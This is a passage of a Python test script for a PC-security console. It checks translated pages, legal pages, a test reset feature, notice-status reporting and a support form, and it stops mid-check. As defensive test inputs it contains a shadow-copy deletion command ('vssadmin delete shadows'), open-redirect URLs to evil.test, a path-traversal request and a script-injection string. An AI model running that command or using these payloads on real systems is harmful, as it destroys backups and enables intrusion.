_plans = re.search(r"<article>.*?</article>", _man["/manual/plans", "ja"].text, re.S).group(0)
check("標準プラン" not in _plans and "登録しない" not in visible(_plans), "...it speaks of no plan where none is sold, and of no download where there is none")
_ready, _price, billing.ready, billing.price = billing.ready, billing.price, lambda: True, lambda i: {"amount": 300, "currency": "jpy", "monthly": True, "tax": ""}
r = TestClient(app).get("/manual/plans?lang=ja")
billing.ready, billing.price = _ready, _price
check("パソコン 1 台につき 月 300 円" in r.text and f"月 {settings.ai_per_pc} 回" in r.text, "...where it is sold, the price and the readings are those of the settings")
check(TestClient(app).get("/manual/", follow_redirects=False).headers.get("location") == "/manual" and TestClient(app).get("/manual/nothing").status_code == 404
      and TestClient(app).get("http://testserver//example.org/", follow_redirects=False).headers.get("location", "/x") in ("/x", "/example.org") and TestClient(app).get("/site/../pages.json").status_code == 404,
      "an address with a stroke at its end is led on, never to another site; one that is not there is not found")
import shutil as _sh, tempfile as _tf
_site = pathlib.Path(_tf.mkdtemp()) / "site"
_sh.copytree(sitefiles.DIR, _site, ignore=_sh.ignore_patterns("static"))
_dir, sitefiles.DIR = sitefiles.DIR, _site
sitefiles._held.clear()
check(TestClient(app).get("/new-page").status_code == 404, "a page that is not in the list is not there")
_list = _json.loads((_site / "pages.json").read_text(encoding="utf-8"))
_w = _json.loads((_site / "lang" / "ja.json").read_text(encoding="utf-8"))
(_site / "pages.json").write_text(_json.dumps(_list + [{**_list[0], "path": "/new-page", "title": "A new title"}]), encoding="utf-8")
(_site / "lang" / "ja.json").write_text(_json.dumps({**_w, "A new title": "新しい題"}), encoding="utf-8")
time.sleep(sitefiles.LOOK_EVERY + .2)
check("<h1>新しい題</h1>" in TestClient(app).get("/new-page?lang=ja").text and "https://console.example.org/new-page" in TestClient(app).get("/sitemap.xml").text,
      "...put there while the server runs, it is, with its words, and in the list for search engines")
(_site / "pages.json").write_text("[{", encoding="utf-8")
time.sleep(sitefiles.LOOK_EVERY + .2)
check(TestClient(app).get("/new-page").status_code == 200, "...a list that cannot be read leaves the pages as they were")
sitefiles.DIR = _dir
sitefiles._held.clear()
r = TestClient(app).get("/robots.txt")
check("Sitemap: https://console.example.org/sitemap.xml" in r.text and "Disallow: /\n" not in r.text, "robots.txt names that list")
settings.public_url = _was
r = A.get("/")
check("ログアウト" in r.text and 'class="front"' not in r.text and 'class="fbar"' not in r.text, "...and who is signed in sees the console there, as before")

# --- the notation under the Act on Specified Commercial Transactions: readable before paying, by anybody
r = TestClient(app).get("/legal", follow_redirects=False)
page = visible(r.text)
check(r.status_code == 200 and "特定商取引法に基づく表記" in page and "販売事業者" in page and "解約" in page and "返金" in page and "インボイス" in page
      and "ログインの画面へ" in page and not [w for w in JARGON if w in page],
      "the page that says who sells the plan and how to stop is open without a login, in plain words")
r = A.get("/legal")
check(r.status_code == 200 and "販売事業者" in visible(r.text) and "ログアウト" in r.text, "...and inside the console for who is signed in")

r = TestClient(app).get("/terms", follow_redirects=False)
page = visible(r.text)
check(r.status_code == 200 and "利用規約" in page and "返金しません" in page and "責任を負いません" in page and "運営" not in page and "保証するものではありません" in page
      and "東京地方裁判所" in page and 'href="/legal"' in r.text and not [w for w in JARGON if w in page],
      "the terms of use are open without a login, in plain words, and point to the page of who sells")
_terms = {}
for _l, _w in (("ja", ("故意または重大な過失", "消費者")), ("en", ("PAPS is not liable", "gross negligence", "consumer", "the Japanese text applies")),
               ("ko", ("책임을 지지 않습니다", "중대한 과실", "소비자", "일본어 본문을 따릅니다"))):
    _t = TestClient(app).get("/terms", headers={"Accept-Language": _l}).text
    _terms[_l] = _t[_t.index('<div class="terms">'):]
    check(all(w in _terms[_l] for w in _w), f"the terms of use in the reader's language: {_l}")
check(len({(t.count("<h3>"), t.count("<li>")) for t in _terms.values()}) == 1, "...and the three have the same sections and points")
r = TestClient(app).get("/signup", follow_redirects=False)
check('href="/terms"' in r.text and "同意" in visible(r.text), "who registers is told of the terms before the button")
r = A.get("/terms")
check(r.status_code == 200 and "利用規約" in visible(r.text) and "ログアウト" in r.text, "...and the terms inside the console for who is signed in")

# --- English and Korean (app/i18n.py): the code says everything in English, ja.json and ko.json
#     turn it into the other two. An organization that reads English sees no Japanese of ours.
import html as _html  # noqa: E402
import lang_check  # noqa: E402  (tools/lang_check.py: the code and the two files, compared)
problems = lang_check.check()
check(not problems, "every sentence of the pages has its Japanese and its Korean, with the same holes, and no word the pages avoid"
      + "".join(f"\n      {line}" for line in problems[:20]))

_KANA = re.compile(r"[\u3040-\u30ff\u4e00-\u9fff]")
_HANGUL = re.compile(r"[\uac00-\ud7a3]")
def ours(html):
    """What a page says, without the names of the three languages in its menu."""
    html = re.sub(r'<form class="langs".*?</form>', "", html, flags=re.S)
    html = re.sub(r'<span class="code">.*?</span>', "", html, flags=re.S)      # a command to type, spelled as the product spells it
    return _html.unescape(re.sub(r"<[^>]+>", "", re.sub(r"<script\b[^>]*>.*?</script>", "", html, flags=re.S)))

for code, word in (("en", "Log in"), ("ko", "로그인")):
    c = TestClient(app, lang=code)
    pages = c.get("/login").text + c.get("/signup").text
    check(f'<html lang="{code}">' in pages and word in ours(pages) and not _KANA.search(ours(pages))
          and (code == "ko") == bool(_HANGUL.search(ours(pages))),
          f"a browser set to {code} gets the login and registration pages in its language")
r = TestClient(app, lang="fr-FR, de;q=0.8").get("/login")
check('<html lang="en">' in r.text and "Log in" in ours(r.text), "a language the pages do not have falls back to English")
r = TestClient(app, lang="fr, ko;q=0.5, ja;q=0.9").get("/login")
check('<html lang="ja">' in r.text, "the browser's order of preference is followed")

I = TestClient(app, lang="en")
signup(I, "Acme Intl", "int@acme.test", "password-I1")
with SessionLocal() as s:
    int_user = s.query(User).filter(User.email == "int@acme.test").one()
    int_tid = int_user.tenant_id
    check(int_user.lang == "en", "who registers is remembered with the language they registered in")
home = I.get("/").text
check("No PCs are registered yet" in ours(home) and not _KANA.search(ours(home)) and "Log out" in home and ">日本語</option>" in home and ">한국어</option>" in home,
      "the home page in English, with the other two languages on offer")
int_code = make_token(I)
int_agent = TestClient(app, lang="")          # a PC: it names no language
r = int_agent.post("/api/v1/enroll", json={"token": int_code, "hostname": "WIN-INT", "os": "Windows 11", "version": "1.0.2.26", "user": "Kim"})
INT_AUTH = {"Authorization": f"Bearer {r.json()['agent_key']}"}
sent_int = []
keep_mail = (settings.smtp_host, settings.smtp_from, mailer.transport)
settings.smtp_host, settings.smtp_from, mailer.transport = "smtp.test", "sheepdog@console.test", sent_int.append
try:
    r = int_agent.post("/api/v1/alerts", headers=INT_AUTH, json={"alerts": [
        {**alert("shadow_delete_vssadmin", "Shadow copies deleted", "critical", Image="C:\\Windows\\System32\\vssadmin.exe",
                 CommandLine="vssadmin delete shadows /all /quiet"), "host": "WIN-INT"},
        {**alert("made_up_rule", "Something odd", "medium", category="registry_event", Image="C:\\x.exe"), "host": "WIN-INT"}]})
finally:
    settings.smtp_host, settings.smtp_from, mailer.transport = keep_mail
check(r.status_code == 200 and len(sent_int) == 1 and str(sent_int[0]["Subject"]).startswith("[sheepdog] Important notice: ")
      and "Dear Acme Intl," in sent_int[0].get_content() and "Kim's PC" in sent_int[0].get_content() and not _KANA.search(sent_int[0].get_content()),
      "the mail about a notice is written in the organization's language, though the PC that caused it names none")
with SessionLocal() as s:
    int_pc = s.query(Agent).filter(Agent.tenant_id == int_tid).one().id
    int_alerts = [a.id for a in s.query(Alert).filter(Alert.tenant_id == int_tid).order_by(Alert.id)]
INT_PAGES = ["/", "/alerts", "/alerts?f=done", f"/alerts/{int_alerts[0]}", f"/alerts/{int_alerts[1]}", f"/alerts/{int_alerts[1]}/quiet",
             "/pcs", "/pcs/add", "/pcs/add?how=code", "/search", "/credits",
             *[f"/pcs/{int_pc}{part}" for part in ("", "/apps", "/log", "/hist", "/hist/all", "/net", "/guard", "/about", "/settings", "/autoruns", "/isolate", "/remove")],
             *[f"/settings?s={k}" for k in SETTINGS_PARTS + ("ai", "plan")]]
def crawl(client):
    out = {}
    for path in INT_PAGES:
        r = client.get(path)
        out[path] = ours(r.text) if r.status_code == 200 else f"({r.status_code})"
    return out
en_pages = crawl(I)
left = sorted(p for p, text in en_pages.items() if _KANA.search(text) or _HANGUL.search(text) or text.startswith("("))
check(not left, f"every page of an organization that reads English is in English {left}")
detail = en_pages[f"/alerts/{int_alerts[0]}"]
check("Kim's PC" in "".join(en_pages.values()) and "Disconnect the PC from the network at once." in detail
      and "This is done just before an attack that encrypts files." in detail,
      "a rule's own sentences (what happened, why, what to do) are shown in English")
# (/credits lists the published rules by the titles their authors gave them)
jargon = sorted({w for path, text in en_pages.items() if path != "/credits" for w in lang_check.JARGON_EN if re.search(rf"\b{w}s?\b", lang_check._plain(text).lower())})
check(not jargon, f"the English pages keep to plain words too {jargon}")

r = I.get("/lang/ko?next=/alerts", follow_redirects=False)
check(r.status_code == 303 and r.headers["location"] == "/alerts" and I.cookies.get(i18n.COOKIE) == "ko", "choosing a language comes back to the page one was on")
with SessionLocal() as s:
    check(s.query(User).filter(User.email == "int@acme.test").one().lang == "ko", "...and is remembered for the person")
ko_pages = crawl(I)
left = sorted(p for p, text in ko_pages.items() if _KANA.search(text) or not _HANGUL.search(text) or text.startswith("("))
check(not left, f"every page in Korean has Korean on it and no Japanese {left}")
check("Kim 님의 PC" in "".join(ko_pages.values()) and "로그아웃" in I.get("/").text, "a PC is called by its person's name, the Korean way")
# English left on a Korean page: the sentences of the code that the page shows as they are
en_left = sorted({k for text in ko_pages.values() for k in lang_check.load("ko.json")
                  if len(k) > 25 and "{" not in k and "<" not in k and k in text and lang_check.load("ko.json")[k] != k})
check(not en_left, f"no sentence stays in English on a Korean page {en_left[:5]}")
for bad_next in ("//evil.test/x", "https://evil.test/", "/\\evil.test", "evil"):
    r = I.get("/lang/en", params={"next": bad_next}, follow_redirects=False)
    check(r.headers["location"] == "/", f"the language link does not send anybody to another site ({bad_next})")
check(I.get("/lang/xx?next=/pcs", follow_redirects=False).headers["location"] == "/pcs" and I.cookies.get(i18n.COOKIE) == "en",
      "a language the pages do not have changes nothing")
# the list of languages on every page: a form (it works without scripts), the one in use chosen
r = I.get("/lang", params={"to": "ja", "next": "/settings"}, follow_redirects=False)
home, signin = I.get("/").text, TestClient(app, lang="fr").get("/login").text
check(r.status_code == 303 and r.headers["location"] == "/settings" and I.cookies.get(i18n.COOKIE) == "ja"
      and re.search(r'<form class="langs" method="get" action="/lang">\s*<select name="to"[^>]*>.*?<option value="ja" lang="ja" selected>日本語</option>.*?</select>\s*<input type="hidden" name="next" value="/">', home, re.S)
      and home.count("<option value=") >= 3 and '<a href="/lang/' not in home
      and '<option value="en" lang="en" selected>English</option>' in signin and "Log in" in signin
      and I.get("/lang", params={"to": "ko", "next": "//evil.test/x"}, follow_redirects=False).headers["location"] == "/"
      and I.get("/lang", params={"next": "/pcs"}, follow_redirects=False).headers["location"] == "/pcs" and I.cookies.get(i18n.COOKIE) == "ko",
      "the language is chosen from a list on every page; a browser in a language the pages do not have gets English")
I.get("/lang/ko")
I2 = TestClient(app, lang="en")                # the same person, at another PC whose browser reads English
r = post(I2, "/login", "/login", email="int@acme.test", password="password-I1")
check(r.status_code == 303 and I2.cookies.get(i18n.COOKIE) == "ko" and "로그아웃" in I2.get("/").text,
      "who signs in at another PC gets the language they chose")
# a link on the PC's own page (ui/view.js adminAt) brings the language that page is read in: signed out, too
I3 = TestClient(app, lang="en")
r = I3.get("/lang/ja?next=%2Fsettings%3Fs%3Dplan")
check(r.url.path == "/login" and '<html lang="ja">' in r.text and I3.get("/lang/ja?next=%2Fsettings%3Fs%3Dplan", follow_redirects=False).headers["location"] == "/settings?s=plan",
      "a link from the PC's page opens the login page in the language of that page")
r = post(I3, "/login", "/login", email="int@acme.test", password="password-I1")
r = I3.get("/lang/ja?next=%2Fsettings%3Fs%3Dplan")
check(r.status_code == 200 and str(r.url).endswith("/settings?s=plan") and '<html lang="ja">' in r.text, "...and, signed in, the page it names in that language")
I.get("/lang/ko")
ja_home = A.get("/").text
check('<html lang="ja">' in ja_home and "ログアウト" in ja_home and "Log out" not in ours(ja_home) and "Settings" not in ours(ja_home),
      "a Japanese reader's pages are as they were")

# what the server wrote into a record by itself is kept in Japanese and said in the reader's language
with i18n.use_lang("en"):
    from app import attention, plain as _plain_mod
    check(i18n.stored(attention.BULK_NOTE) == "Marked all as handled" and i18n.stored("AI の見立て: fine") == "AI's assessment: fine"
          and i18n.stored("自分で書いたメモ") == "自分で書いたメモ", "a note the server wrote is translated; what a person typed is not")
    class _Pc:
        def __init__(self, name, host="WIN-1"): self.display_name, self.hostname = name, host
    now_ = dt.datetime(2026, 12, 29, 3, 0)
    check([_plain_mod.pc_label(_Pc(n)) for n in ("Suzuki", "", "Shared (office)", "Reception PC", "鈴木さん")]
          == ["Suzuki's PC", "PC “WIN-1”", "Shared (office) PC", "Reception PC", "鈴木さん's PC"]
          and _plain_mod.when(now_ - dt.timedelta(minutes=5), now_) == "5 min ago"
          and _plain_mod.when(dt.datetime(2026, 3, 4, 2, 2), now_) == "Mar 4 11:02" and _plain_mod.full_time(dt.datetime(2026, 3, 4, 2, 2)) == "Mar 4, 2026 11:02",
          "names of PCs and times, the English way")
with i18n.use_lang("ko"):
    check(_plain_mod.when(dt.datetime(2026, 3, 4, 2, 2), now_) == "3월 4일 11:02" and _plain_mod.pc_label(_Pc("")) == "PC “WIN-1”", "...and the Korean way")
new_year = dt.datetime(2027, 1, 1, 3, 0)
said = {}
for code in ("ja", "en", "ko"):
    with i18n.use_lang(code):
        said[code] = [_plain_mod.when(t, new_year) for t in (dt.datetime(2026, 12, 1, 3, 4), dt.datetime(2026, 12, 31, 9, 40))]
check(said == {"ja": ["2026 年 12 月 1 日 12:04", "昨日 18:40"], "en": ["Dec 1, 2026 12:04", "yesterday 18:40"], "ko": ["2026년 12월 1일 12:04", "어제 18:40"]},
      "a time in the year before is said with its year, and still with its hour")
check(explain("shadow_delete_vssadmin", "process_creation", "critical")["todo"] == "すぐにパソコンをネットワークから切り離してください。", "...and Japanese as before")
from app import ai as _ai  # noqa: E402
check(_ai.system_for("ja") == _ai.SYSTEM and "plain English" in _ai.system_for("en") and "plain Korean" in _ai.system_for("ko")
      and "Japanese" not in _ai.system_for("en").split("Write for that person")[1],
      "the AI is asked to answer in the organization's language (Japanese: the request is word for word what it was)")
with SessionLocal() as s:
    t_int, a_int = s.get(Tenant, int_tid), s.get(Alert, int_alerts[0])
    body_ko, key_ko = _ai.payload(s, t_int, a_int, s.get(Agent, int_pc))
    s.query(User).filter(User.email == "int@acme.test").update({User.lang: ""})
    s.flush()
    body_ja, key_ja = _ai.payload(s, t_int, a_int, s.get(Agent, int_pc))
    s.rollback()
check(body_ko.get("answer_in") == "ko" and _HANGUL.search(body_ko["rule"]["meaning"]) and "answer_in" not in body_ja
      and _KANA.search(body_ja["rule"]["meaning"]) and key_ko != key_ja,
      "what the AI is sent names the language; an organization with none set is read in Japanese, under the key it had before")

# --- 「テスト用のリセット」: an organization that is trying things out puts its records back to the start (app/reset.py)
from app import reset as RS  # noqa: E402
from app.models import Analysis, Notification, Quiet  # noqa: E402
ratelimit._buckets.clear()
RT = TestClient(app)
signup(RT, "試す団体", "reset@example.org", "reset-password-1")
with SessionLocal() as s:
    r_user = s.query(User).filter(User.email == "reset@example.org").one()
    r_tid, r_uid = r_user.tenant_id, r_user.id
r_key = TestClient(app).post("/api/v1/enroll", json={"token": make_token(RT), "hostname": "WIN-TRY"}).json()["agent_key"]
R_AUTH = {"Authorization": f"Bearer {r_key}"}
def r_count(model, tid=None):
    with SessionLocal() as s:
        return s.query(model).filter(model.tenant_id == (tid or r_tid)).count()
r_file = dict(Image=WORD, Signer="Microsoft Corporation", TargetFilename=cache("try", "Q1W2E3R4", "reset.min[1].js"))
r_shape = KN.of("office_drops_executable", "high", r_file)
k_send(kn(**r_file), kn("ps_encoded", "medium", "process_creation", **enc_by("x")), auth=R_AUTH)
with SessionLocal() as s:
    r_first, r_second = [a.id for a in s.query(Alert).filter(Alert.tenant_id == r_tid).order_by(Alert.id)]
post(RT, f"/alerts/{r_first}/resolve", f"/alerts/{r_first}", resolution="benign", note="")
with SessionLocal() as s:
    q = Quiet(tenant_id=r_tid, agent_id=None, rule_id="ps_encoded", actor_name="pwsh.exe", actor_signer="Microsoft Corporation",
              alert_id=r_second, created_by=r_uid)
    s.add(q)
    s.flush()
    s.query(Alert).filter(Alert.id == r_second).update({Alert.status: "resolved", Alert.resolution: "quiet", Alert.quiet_id: q.id})
    r_pc = s.query(Agent).filter(Agent.tenant_id == r_tid).one().id
    s.add(Analysis(tenant_id=r_tid, agent_id=r_pc, alert_id=r_first, rule_id="office_drops_executable", key="k" * 64, state="done", charged="plan", verdict="safe"))
    s.add(Notification(tenant_id=r_tid, agent_id=r_pc, rule_id="office_drops_executable", alert_id=r_first))
    s.commit()
others = (r_count(Alert, k_tid), r_count(ShapeTenant, k_tid))
before = k_shape(r_shape)
page = RT.get("/settings?s=reset").text
r = post(RT, "/settings/reset", "/settings", what=["alerts", "quiet", "known"], sure="1")
check("テスト用のリセット" not in page and r.status_code == 303 and r_count(Alert) == 2 and r_count(Quiet) == 1 and before == (1, 0, 0, 1, 0, ""),
      "an organization the operator did not name is not offered the reset, and asking for it deletes nothing")
settings.debug_tenants = str(r_tid)
page = RT.get("/settings?s=reset").text
check("テスト用のリセット" in page and "お知らせをすべて (2 件)" in visible(page) and "の設定 (1 件)" in visible(page) and "覚え (1 件)" in visible(page)
      and not [w for w in JARGON if w in visible(page)] and "テスト用のリセット" not in KT.get("/settings").text,
      "named by the operator, its settings have the part, with how much there is of each; another organization's have not")
r1 = post(RT, "/settings/reset", "/settings?s=reset", sure="1")
said1 = RT.get("/settings?s=reset").text
r2 = post(RT, "/settings/reset", "/settings?s=reset", what=["alerts"])
check(r1.status_code == 303 and r2.status_code == 303 and r_count(Alert) == 2 and "消すものを選んでください" in said1
      and "チェックを入れてください" in RT.get("/settings?s=reset").text,
      "nothing chosen, or not confirmed: nothing is deleted")
post(RT, "/settings/reset", "/settings?s=reset", what=["known"], sure="1")
check(r_count(ShapeTenant) == 0 and k_shape(r_shape) == (0, 0, 0, 0, 0, "") and r_count(Alert) == 2 and r_count(Quiet) == 1,
      "what it judged is taken out of the ledger with its part of the counts; the rest stays")
k_send(kn(**{**r_file, "TargetFilename": cache("try", "Z0X9C8V7", "reset.min[2].js")}), auth=R_AUTH)
with SessionLocal() as s:
    r_third = s.query(Alert).filter(Alert.tenant_id == r_tid).order_by(Alert.id.desc()).first()
    check(r_third.status == "open", "...and the next one of that shape waits for somebody again")
post(RT, "/settings/reset", "/settings?s=reset", what=["quiet"], sure="1")
with SessionLocal() as s:
    a2 = s.get(Alert, r_second)
    check(r_count(Quiet) == 0 and (a2.status, a2.resolution, a2.quiet_id) == ("resolved", "benign", None) and r_count(Alert) == 3,
          "the standing 「今後も問題なしにする」 go; what was filed under them stays settled")
r = post(RT, "/settings/reset", "/settings?s=reset", what=["alerts"], sure="1")
said = RT.get("/settings?s=reset").text
with SessionLocal() as s:
    left_over = [(x.alert_id, x.charged) for x in s.query(Analysis).filter(Analysis.tenant_id == r_tid)]
check(r_count(Alert) == 0 and r_count(Notification) == 0 and left_over == [(0, "plan")] and "お知らせ 3 件" in said and "お知らせをすべて (0 件)" in visible(said)
      and (r_count(Alert, k_tid), r_count(ShapeTenant, k_tid)) == others,
      "every お知らせ of the organization is deleted with the mails counted for it; the AI's readings stay (the month's count), "
      "without the number of an お知らせ; another organization loses nothing")
k_send(kn(**r_file), auth=R_AUTH)
check(r_count(Alert) == 1 and RT.get("/alerts").status_code == 200 and RT.get("/").status_code == 200, "...and it goes on from nothing: the next one arrives and the pages open")
settings.debug_tenants = ""

# --- what became of a PC's notices goes back to that PC (its own list shows 「問題なし」 and by whom) ---
from app import attention as _att  # noqa: E402
check(_att.settled_key("2026-12-29T07:11:26.123Z", "ps_encoded") == "5eee273a5f825c2a" and _att.settled_key("a", "bc") != _att.settled_key("ab", "c"),
      "the number an お知らせ is named by is the one the PC makes of its own line (tests/agent/localui_test.c)")
with SessionLocal() as s:
    st_agent = s.get(Agent, agent_ui_id)
    st_tid = st_agent.tenant_id
    s.query(Alert).filter(Alert.agent_id == agent_ui_id).update({Alert.status: "resolved", Alert.resolution: "benign", Alert.ts: ""})
    for i, (status, res, note) in enumerate([("open", "", ""), ("resolved", "quiet", ""), ("resolved", "known", ""), ("resolved", "ai", ""),
                                             ("resolved", "benign", ""), ("resolved", "handled", ""),
                                             ("resolved", "handled", _att.DEALT_NOTE), ("open", "kept", "")]):
        s.add(Alert(tenant_id=st_tid, agent_id=agent_ui_id, ts="2026-12-29T08:00:0%d.000Z" % i, rule_id="st_rule", title="t", level="medium",
                    status=status, resolution=res, resolve_note=note))
    s.commit()
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.2.27"})
check(r.status_code == 200 and "settled" not in r.json(), "a PC that does not ask is not told (an older version)")
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.2.28", "settled": 1})
st_said = dict((x[1:], x[0]) for x in r.json().get("settled", "").split())
st_want = {_att.settled_key("2026-12-29T08:00:0%d.000Z" % i, "st_rule"): c for i, c in [(1, "a"), (2, "a"), (3, "i"), (4, "b"), (5, "h"), (6, "u")]}
check(r.status_code == 200 and st_said == st_want,
      "a PC that asks is told which of its お知らせ are settled and how: by itself, by the AI, by a person, from its own page; "
      "an open one is not named, and one without a time neither")
check(len(r.json()["settled"]) < 4000 and re.fullmatch(r"([a-z][0-9a-f]{16}( |$))*", r.json()["settled"]) is not None,
      "...as numbers only: nothing of what was found goes back")
with SessionLocal() as s:
    for i in range(_att.SETTLED_LOOK + 20):
        s.add(Alert(tenant_id=st_tid, agent_id=agent_ui_id, ts="2026-12-29T09:%02d:%02d.000Z" % (i // 60, i % 60), rule_id="st_many", title="t",
                    level="low", status="resolved", resolution="quiet"))
    s.commit()
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.2.28", "settled": 1})
check(len(r.json()["settled"].split()) == _att.SETTLED_LOOK and len(r.json()["settled"]) < 2000,
      "no more than the PC's own list holds (%d), which fits what the PC reads of the answer" % _att.SETTLED_LOOK)

# --- a PC that asks with 2 is told of every one of them how it stands, by whose word, and when ---
from app.models import Analysis as _An  # noqa: E402
with SessionLocal() as s:
    s.query(Alert).filter(Alert.agent_id == agent_ui_id).update({Alert.ts: ""})
    w_at, w_done = dt.datetime(2026, 12, 29, 10, 0, 5), dt.datetime(2026, 12, 29, 10, 0, 53)
    w_rows = [("q", "resolved", "quiet", "", "medium"), ("p", "resolved", "known", KN.NOTE_OWN_PERSON, "medium"),
              ("k", "resolved", "known", KN.NOTE_OWN_AI, "medium"), ("a", "resolved", "known", KN.NOTE_OWN, "medium"),
              ("m", "resolved", "known", KN.NOTE_AI, "medium"), ("o", "resolved", "known", KN.NOTE_ALL, "low"),
              ("i", "resolved", "ai", "AI の見立て: x", "high"), ("b", "resolved", "benign", "", "medium"), ("h", "resolved", "handled", "", "high"),
              ("u", "resolved", "handled", _att.DEALT_NOTE, "medium"), ("r", "open", "", "", "high"), ("c", "open", "", "", "high"),
              ("w", "open", "", "", "medium"), ("n", "open", "", "", "low"),
              ("e", "resolved", "ai_unsure", "AI の見立て: x", "high"), ("d", "resolved", "ai_danger", "AI の見立て: x", "high")]
    w_ids = {}
    for i, (c, status, res, note, level) in enumerate(w_rows):
        a = Alert(tenant_id=st_tid, agent_id=agent_ui_id, ts="2026-12-29T10:00:%02d.000Z" % i, rule_id="way_rule_" + c, title="t", level=level,
                  received_at=w_at, status=status, resolution=res, resolve_note=note, resolved_at=w_done if status == "resolved" else None)
        s.add(a)
        s.flush()
        w_ids[c] = a.id
    s.add(_An(tenant_id=st_tid, agent_id=agent_ui_id, alert_id=w_ids["r"], state="pending"))
    s.add(_An(tenant_id=st_tid, agent_id=agent_ui_id, alert_id=w_ids["c"], state="done", verdict="check", done_at=w_done))
    s.commit()
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.3.6", "settled": 3})
w_said = {x[1:17]: (x[0], x[17:]) for x in r.json()["settled"].split()}
def _hex(t):
    return "%x" % int(t.replace(tzinfo=dt.timezone.utc).timestamp())
w_want = {_att.settled_key("2026-12-29T10:00:%02d.000Z" % i, "way_rule_" + c): (c, ".%s.%s" % (_hex(w_at), "0" if c in "rwn" else _hex(w_done)))
          for i, (c, *_) in enumerate(w_rows)}
check(w_said == w_want, "a PC that asks with 3 is told of each お知らせ how it stands and by whose word (an administrator, the AI, the operator; "
      "being read, waiting, only recorded), when it arrived and when it was judged")
check(re.fullmatch(r"([a-z][0-9a-f]{16}\.[0-9a-f]+\.[0-9a-f]+( |$))*", r.json()["settled"]) is not None and 36 * _att.SETTLED_LOOK < 4096,
      "...as letters and numbers only, and as many as the PC's list holds fit what the PC keeps (SD_SETTLED_MAX)")
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.2.28", "settled": 1})
check(sorted(x[0] for x in r.json()["settled"].split()) == sorted("aaaaaaibhuih") and all(len(x) == 17 for x in r.json()["settled"].split()),
      "a PC of the version before gets what it knows: the settled ones alone, one letter for all that went by itself")

# --- ...and the console's own pages draw the same four steps ---
def _steps_of(page):
    return [re.sub(r"<[^>]+>|\s+", " ", x).split() for x in re.findall(r"<li class=\"(?:on|now|off|rec|blk)\">(.*?)</li>", page, re.S)]
def _way(c):
    return _steps_of(A.get(f"/alerts/{w_ids[c]}").text)
w_heads = {c: [x[0] for x in _way(c)] for c in ("q", "o", "b", "w", "n")}
check(all(len(x) == 4 and x[:2] == ["検出", "送信"] for x in w_heads.values())
      and [x[2:] for x in w_heads.values()] == [["自動で照合", "問題なし"], ["自動で照合", "問題なし"], ["担当者が確認", "問題なし"], ["確認待ち", "結果はまだです"], ["判定は不要", "記録のみ"]],
      "the page of an お知らせ shows found, sent, judged and the result as four steps, also while nobody has settled it")
w_page = A.get(f"/alerts/{w_ids['m']}").text
check("元の判断: AI (続けて問題なし)" in w_page and "届いて 48 秒後" in w_page and "元の判断: sheepdog DB" in A.get(f"/alerts/{w_ids['o']}").text
      and "元の判断: 担当者 (今後も問題なし)" in A.get(f"/alerts/{w_ids['q']}").text and not [w for w in JARGON if w in w_page],
      "one that was settled by itself says whose word that goes back to, and how long it took")
w_hist = _steps_of(A.get(f"/pcs/{agent_ui_id}/hist").text)
check(len(w_hist) % 4 == 0 and len(w_hist) >= 4 * 13 and "AI が確認中" in " ".join(" ".join(x) for x in w_hist), "the PC's 検出履歴 at the console has the steps on every line")

# --- Support: an organization writes to the people who run the server, and reads their answer ---
from app import support as _sup
from app.models import SupportMessage as _SM, SupportThread as _ST
check("/support" not in A.get("/").text and A.get("/support", follow_redirects=False).headers["location"] == "/"
      and A.post("/support", data={"subject": "x", "text": "x"}, follow_redirects=False).headers["location"] == "/",
      "問い合わせ is not there until the server says that somebody answers (SHEEPDOG_SUPPORT_CHAT)")
settings.support_chat = True
s_page = A.get("/support").text
s_csrf = re.search(r'name="csrf" value="([^"]+)"', s_page).group(1)
check('href="/support"' in A.get("/").text and "平日 2 営業日以内にお返事します" in s_page and 'name="subject"' in s_page
      and "sheepdog サポートに問い合わせる" in A.get("/").text and not [w for w in JARGON if w in s_page],
      "with it on, the menu and the pages lead there, and the page says when an answer comes")
s_draft = A.get(f"/support/new?alert={first_alert_id}").text
s_text = re.search(r'<textarea name="text"[^>]*>(.*?)</textarea>', s_draft, re.S).group(1)
check(f'name="alert" value="{first_alert_id}"' in s_draft and "検出の内容: 中身を隠した命令" in s_text and "日時: " in s_text and "whoami" not in s_text
      and "WIN-" not in s_text and "送られるのは、下に書いてある内容だけです" in s_draft and f'/support/new?alert={first_alert_id}' in A.get(f"/alerts/{first_alert_id}").text
      and 'name="alert"' not in B.get(f"/support/new?alert={first_alert_id}").text,
      "from a notice the form starts with what, when and which app - no command, no name of a PC - and never from another organization's")
with SessionLocal() as s:
    n0 = s.query(_ST).count()
r = A.post("/support", data={"subject": "x", "text": "x", "csrf": "wrong"}, follow_redirects=False)
r2 = A.post("/support", data={"subject": "件名", "text": "あ" * 2001, "csrf": s_csrf})
r3 = A.post("/support", data={"subject": " ", "text": "書いた文", "csrf": s_csrf})
r4 = V.post("/support", data={"subject": "x", "text": "x", "csrf": re.search(r'name="csrf" value="([^"]+)"', V.get("/support").text).group(1)}, follow_redirects=False)
with SessionLocal() as s:
    check(s.query(_ST).count() == n0 and "2000 文字まで" in r2.text and "件名を入力してください" in r3.text and "書いた文" in r3.text
          and 'name="subject"' not in V.get("/support").text and r4.status_code == 303,
          "without the token, too long, without a subject or by a viewer nothing is sent, and what was typed is still there")
s_send = {"subject": "使い方 <b>", "text": "1 行目\r\n2 行目 <script>alert(1)</script>\x07", "alert": str(first_alert_id), "csrf": s_csrf}
r = A.post("/support", data=s_send, follow_redirects=False)
r2 = A.post("/support", data=s_send, follow_redirects=False)
s_at = r.headers["location"]
s_id = int(s_at.rsplit("/", 1)[1])
s_page = A.get(s_at).text
with SessionLocal() as s:
    msgs = s.query(_SM).filter(_SM.thread_id == s_id).all()
    check(r2.headers["location"] == s_at and [m.text for m in msgs] == ["1 行目\n2 行目 <script>alert(1)</script>"] and "<script>alert(1)" not in s_page
          and "&lt;script&gt;alert(1)" in s_page and "使い方 &lt;b&gt;" in s_page and "返事待ち" in s_page and f'href="/alerts/{first_alert_id}"' in s_page,
          "what is sent is kept as it was typed, once also when the form is sent twice, and shown as text")
check(B.get(s_at, follow_redirects=False).headers["location"] == "/support" and B.get(s_at + "/after/0").status_code == 404
